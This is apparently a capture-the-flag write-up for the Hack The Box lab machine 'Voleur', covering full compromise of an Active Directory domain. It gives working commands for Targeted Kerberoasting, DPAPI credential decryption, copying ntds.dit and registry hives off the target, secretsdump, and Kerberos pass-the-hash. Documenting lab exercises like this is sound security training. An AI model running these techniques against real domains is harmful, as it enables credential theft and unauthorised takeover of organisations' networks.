# 🗝️ HTB Voleur

```
Machine Information:
Voleur is a Medium difficulty Windows Active Directory machine that starts from an assumed breach scenario, with the attacker given low-privileged domain credentials. NTLM authentication is disabled domain-wide, forcing every tool used against the box to authenticate via Kerberos instead. After configuring Kerberos locally and enumerating SMB shares, a password-protected Excel file leaked on an exposed share reveals a full list of domain users and service accounts along with hints about their privileges. From there, LDAP enumeration with a service account reveals a WriteSPN right over another service account, enabling a Targeted Kerberoasting attack to recover its password and gain WinRM access. A previously deleted domain user is then restored using group privileges (RESTORE_USERS), and DPAPI-protected credentials belonging to that restored user are decrypted to reveal a higher-privileged service account's password. That account's access leads to an SSH private key for a backup service account, granting access to a Linux subsystem over a non-standard port. From there, NTDS.dit, SYSTEM, and SECURITY backup files are recovered and used to extract the Administrator's NT hash, ultimately granting full domain compromise.
```

# 📝 Summary

[#-summary](#-summary)

Voleur is a medium difficulty machine that focuses on Kerberos-only authentication, LDAP/SMB enumeration, Targeted Kerberoasting, AD object restoration, and DPAPI credential decryption.

- We start with low-privileged credentials (`ryan.naylor`) and quickly discover NTLM is disabled domain-wide, so every tool has to be reconfigured to use Kerberos instead.
- After fixing clock skew and configuring `/etc/krb5.conf`, we enumerate SMB shares and find a password-protected Excel sheet listing every user, service account, and relevant hints about their privileges.
- Two service accounts (`svc_ldap`, `svc_iis`) are recovered from the sheet. Using `svc_ldap` we run BloodHound collection over Kerberos and discover it has `WriteSPN` over `svc_winrm`.
- A Targeted Kerberoasting attack against `svc_winrm` recovers its password via hashcat, granting WinRM access to the DC.
- `svc_ldap` is also a member of `RESTORE_USERS`, which lets us restore a deleted user, `todd.wolfe`, from the AD Recycle Bin using `bloodyAD`.
- Todd Wolfe's profile (backed up on the `IT` share) contains DPAPI master key and credential blob files. Decrypting them with Impacket's `dpapi.py` reveals the password for `jeremy.combs`.
- As Jeremy (via WinRM), we locate an SSH private key on an IT share, used to access a Linux subsystem on a non-standard SSH port as a backup service account.
- On that Linux subsystem we recover backed-up copies of `ntds.dit`, `SYSTEM`, and `SECURITY`, run `secretsdump.py` offline, and extract the Administrator's NT hash.
- Using Kerberos pass-the-hash (since NTLM is disabled), we authenticate as Administrator and achieve full domain compromise.

# 🔎 Recon

[#-recon](#-recon)

Starting with an aggressive Nmap scan against the target:

```
sudo nmap -sV -A -p- 10.129.232.130 -oA voleur

Nmap scan report for 10.129.232.130
Host is up (0.14s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-01 19:41:42Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
2222/tcp open  ssh           OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: 7h59m59s
Service Info: Host: DC; OSs: Windows, Linux
```

A few things stand out immediately:
- This is a Domain Controller (`voleur.htb`), with the usual AD ports (Kerberos, LDAP, SMB) open.
- SMB signing is enabled and required.
- Port `2222/tcp` is running SSH on a non-standard port — a detail that becomes relevant much later in the chain.
- Clock skew of almost 8 hours is flagged, which will cause Kerberos authentication to fail until corrected.

We're given low-privileged credentials to start: `ryan.naylor:HollowOct31Nyt`.

# 🔑 Kerberos-Only Environment

[#-kerberos-only-environment](#-kerberos-only-environment)

Attempting standard NTLM authentication fails outright:

```
nxc smb voleur.htb -u ryan.naylor -p 'HollowOct31Nyt'

SMB  10.129.232.130  445  DC  [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB  10.129.232.130  445  DC  [-] voleur.htb\ryan.naylor:HollowOct31Nyt STATUS_NOT_SUPPORTED
```

`NTLM:False` confirms NTLM authentication is disabled domain-wide. Every tool from here on needs to authenticate via Kerberos instead. To make that work:

**1. Fix the clock skew** (Kerberos tickets are rejected outside a ~5 minute window):
```
sudo ntpdate voleur.htb
```

**2. Configure `/etc/krb5.conf`:**
```
[libdefaults]
    default_realm = VOLEUR.HTB
[realms]
    VOLEUR.HTB = {
        kdc = dc.voleur.htb
        admin_server = dc.voleur.htb
    }
[domain_realm]
    .voleur.htb = VOLEUR.HTB
    voleur.htb = VOLEUR.HTB
```

**3. Add hostname entries to `/etc/hosts`:**
```
10.129.232.130 voleur.htb dc.voleur.htb DC.voleur.htb
```

With that in place, Kerberos authentication succeeds:
```
nxc smb dc.voleur.htb -u ryan.naylor -p 'HollowOct31Nyt' -k --shares

SMB  dc.voleur.htb  445  dc  [+] voleur.htb\ryan.naylor:HollowOct31Nyt 
SMB  dc.voleur.htb  445  dc  Share           Permissions     Remark
SMB  dc.voleur.htb  445  dc  ADMIN$                          Remote Admin
SMB  dc.voleur.htb  445  dc  C$                              Default share
SMB  dc.voleur.htb  445  dc  Finance
SMB  dc.voleur.htb  445  dc  HR
SMB  dc.voleur.htb  445  dc  IPC$            READ            Remote IPC
SMB  dc.voleur.htb  445  dc  IT              READ
SMB  dc.voleur.htb  445  dc  NETLOGON        READ            Logon server share
SMB  dc.voleur.htb  445  dc  SYSVOL          READ            Logon server share
```

# 📊 Excel Credential Sheet

[#-excel-credential-sheet](#-excel-credential-sheet)

Browsing the `IT` share (using Impacket's Kerberos-aware smbclient, since the Samba `smbclient` has flaky Kerberos support):

```
impacket-getTGT voleur.htb/ryan.naylor:'HollowOct31Nyt'
export KRB5CCNAME=ryan.naylor.ccache
impacket-smbclient -k -no-pass dc.voleur.htb
use IT
```

A password-protected Excel sheet was found and cracked offline, revealing a staff and service-account credential/notes table:

| User | Role | Group | Notes |
|---|---|---|---|
| Ryan.Naylor | First-Line Support | SMB | Kerberos Pre-Auth disabled (AS-REP roastable) |
| Marie.Bryant | First-Line Support | SMB | — |
| Lacey.Miller | Second-Line Support | Remote Management Users | — |
| Todd.Wolfe | Second-Line Support | Remote Management Users | Leaver — password reset to `NightT1meP1dg3on14`, account deleted |
| Jeremy.Combs | Third-Line Support | Remote Management Users | Has access to Software folder |
| Administrator | Administrator | Domain Admin | Not used for daily tasks |
| svc_backup | — | Windows Backup | "Speak to Jeremy!" |
| svc_ldap | — | LDAP Services | `M1XyC9pW7qT5Vn` |
| svc_iis | — | IIS Administration | `N5pXyW1VqM7CZ8` |
| svc_winrm | — | Remote Management | Recently reset by Lacey |

# 🩸 BloodHound Collection & WriteSPN

[#-bloodhound-collection--writespn](#-bloodhound-collection--writespn)

With `svc_ldap`'s creds, a TGT is requested and LDAP is enumerated via `netexec`'s BloodHound collector (plain `bloodhound-python`'s Kerberos LDAP bind hit a known bug where it fails to negotiate the required SASL signing layer, silently falling back to disabled NTLM):

```
nxc ldap dc.voleur.htb -u svc_ldap -p 'M1XyC9pW7qT5Vn' -d voleur.htb --bloodhound --collection All -k
```

BloodHound analysis reveals `svc_ldap` holds **WriteSPN** over `svc_winrm` — a classic Targeted Kerberoasting primitive. It's also a member of a group called **RESTORE_USERS**, which becomes relevant later.

```
impacket-getTGT voleur.htb/svc_ldap:'M1XyC9pW7qT5Vn'
export KRB5CCNAME=svc_ldap.ccache

python3 targetedKerberoast.py -d voleur.htb -k --dc-host dc.voleur.htb --dc-ip 10.129.232.130
```

This adds a fake SPN to `svc_winrm`, requests its TGS, and dumps a crackable hash. Cracking it offline with hashcat recovers the password:

```
svc_winrm : AFireInsidedeOzarctica980219afi
```

# 🖥️ WinRM Access as svc_winrm

[#-winrm-access-as-svc_winrm](#-winrm-access-as-svc_winrm)

Since NTLM is disabled, evil-winrm must also authenticate via Kerberos:

```
impacket-getTGT voleur.htb/svc_winrm:'AFireInsidedeOzarctica980219afi'
export KRB5CCNAME=svc_winrm.ccache
evil-winrm -i dc.voleur.htb -r VOLEUR.HTB
```

# ♻️ Restoring a Deleted User & DPAPI

[#-restoring-a-deleted-user--dpapi](#-restoring-a-deleted-user--dpapi)

`svc_ldap`'s membership in `RESTORE_USERS` allows restoring the deleted `todd.wolfe` account directly from AD's Recycle Bin via `bloodyAD`:

```
bloodyAD --host dc.voleur.htb -d voleur.htb -u svc_ldap -p 'M1XyC9pW7qT5Vn' -k get writable
bloodyAD --host dc.voleur.htb -d voleur.htb -u svc_ldap -p 'M1XyC9pW7qT5Vn' -k set restore todd.wolfe
```

Todd Wolfe's old password (`NightT1meP1dg3on14`, from the Excel sheet) still works. A backed-up copy of his profile is found sitting on the `IT` share under `Second-Line Support\Archived Users\todd.wolfe`, avoiding the need for admin rights on `C$`:

```
cd AppData\Roaming\Microsoft\Protect\<SID>
get <masterkey-guid-file>
cd Credentials
get <credential-blob>
```

DPAPI master key decryption, followed by credential blob decryption:

```
impacket-dpapi masterkey -file <masterkey-guid-file> -sid <SID> -password 'NightT1meP1dg3on14'
# Decrypted key: 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83

impacket-dpapi credential -file <credential-blob> -key 0xd2832547...
```

This reveals a stored domain credential:

```
[CREDENTIAL]
Target      : Domain:target=Jezzas_Account
Username    : jeremy.combs
Unknown     : qT3V9pLXyN7W4m
```

# 🔐 SSH Key & NTDS Extraction via Jeremy Combs

[#-ssh-key--ntds-extraction-via-jeremy-combs](#-ssh-key--ntds-extraction-via-jeremy-combs)

Logging in as `jeremy.combs` via evil-winrm (Kerberos), an SSH private key is found on the IT share:

```
C:\IT\Third-Line Support\id_rsa
```

Using that key over the non-standard SSH port identified in the initial Nmap scan, we access a Linux subsystem running on the DC as the backup service account:

```
ssh -i id_rsa svc_backup@voleur.htb -p 2222
```

From there, Windows Server Backup files are located under the mounted filesystem:

```
/mnt/c/IT/Third-Line Support/Backups/Active Directory/ntds.dit
/mnt/c/IT/Third-Line Support/Backups/registry/SECURITY
/mnt/c/IT/Third-Line Support/Backups/registry/SYSTEM
```

Pulled back to the attacking machine and dumped offline:

```
scp -i id_rsa -P 2222 "svc_backup@voleur.htb:/mnt/c/IT/Third-Line Support/Backups/Active Directory/ntds.dit" .
scp -i id_rsa -P 2222 "svc_backup@voleur.htb:/mnt/c/IT/Third-Line Support/Backups/registry/SECURITY" .
scp -i id_rsa -P 2222 "svc_backup@voleur.htb:/mnt/c/IT/Third-Line Support/Backups/registry/SYSTEM" .

secretsdump.py -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
```

This recovers the Administrator's NT hash.

# 👑 Administrator Access

[#-administrator-access](#-administrator-access)

Since NTLM is disabled, the recovered hash is used with Kerberos pass-the-hash rather than a standard NTLM pass-the-hash:

```
impacket-getTGT voleur.htb/administrator -hashes :<NT_HASH>
export KRB5CCNAME=administrator.ccache
evil-winrm -i dc.voleur.htb -r VOLEUR.HTB
```

Resulting in full domain compromise as `voleur\Administrator`.
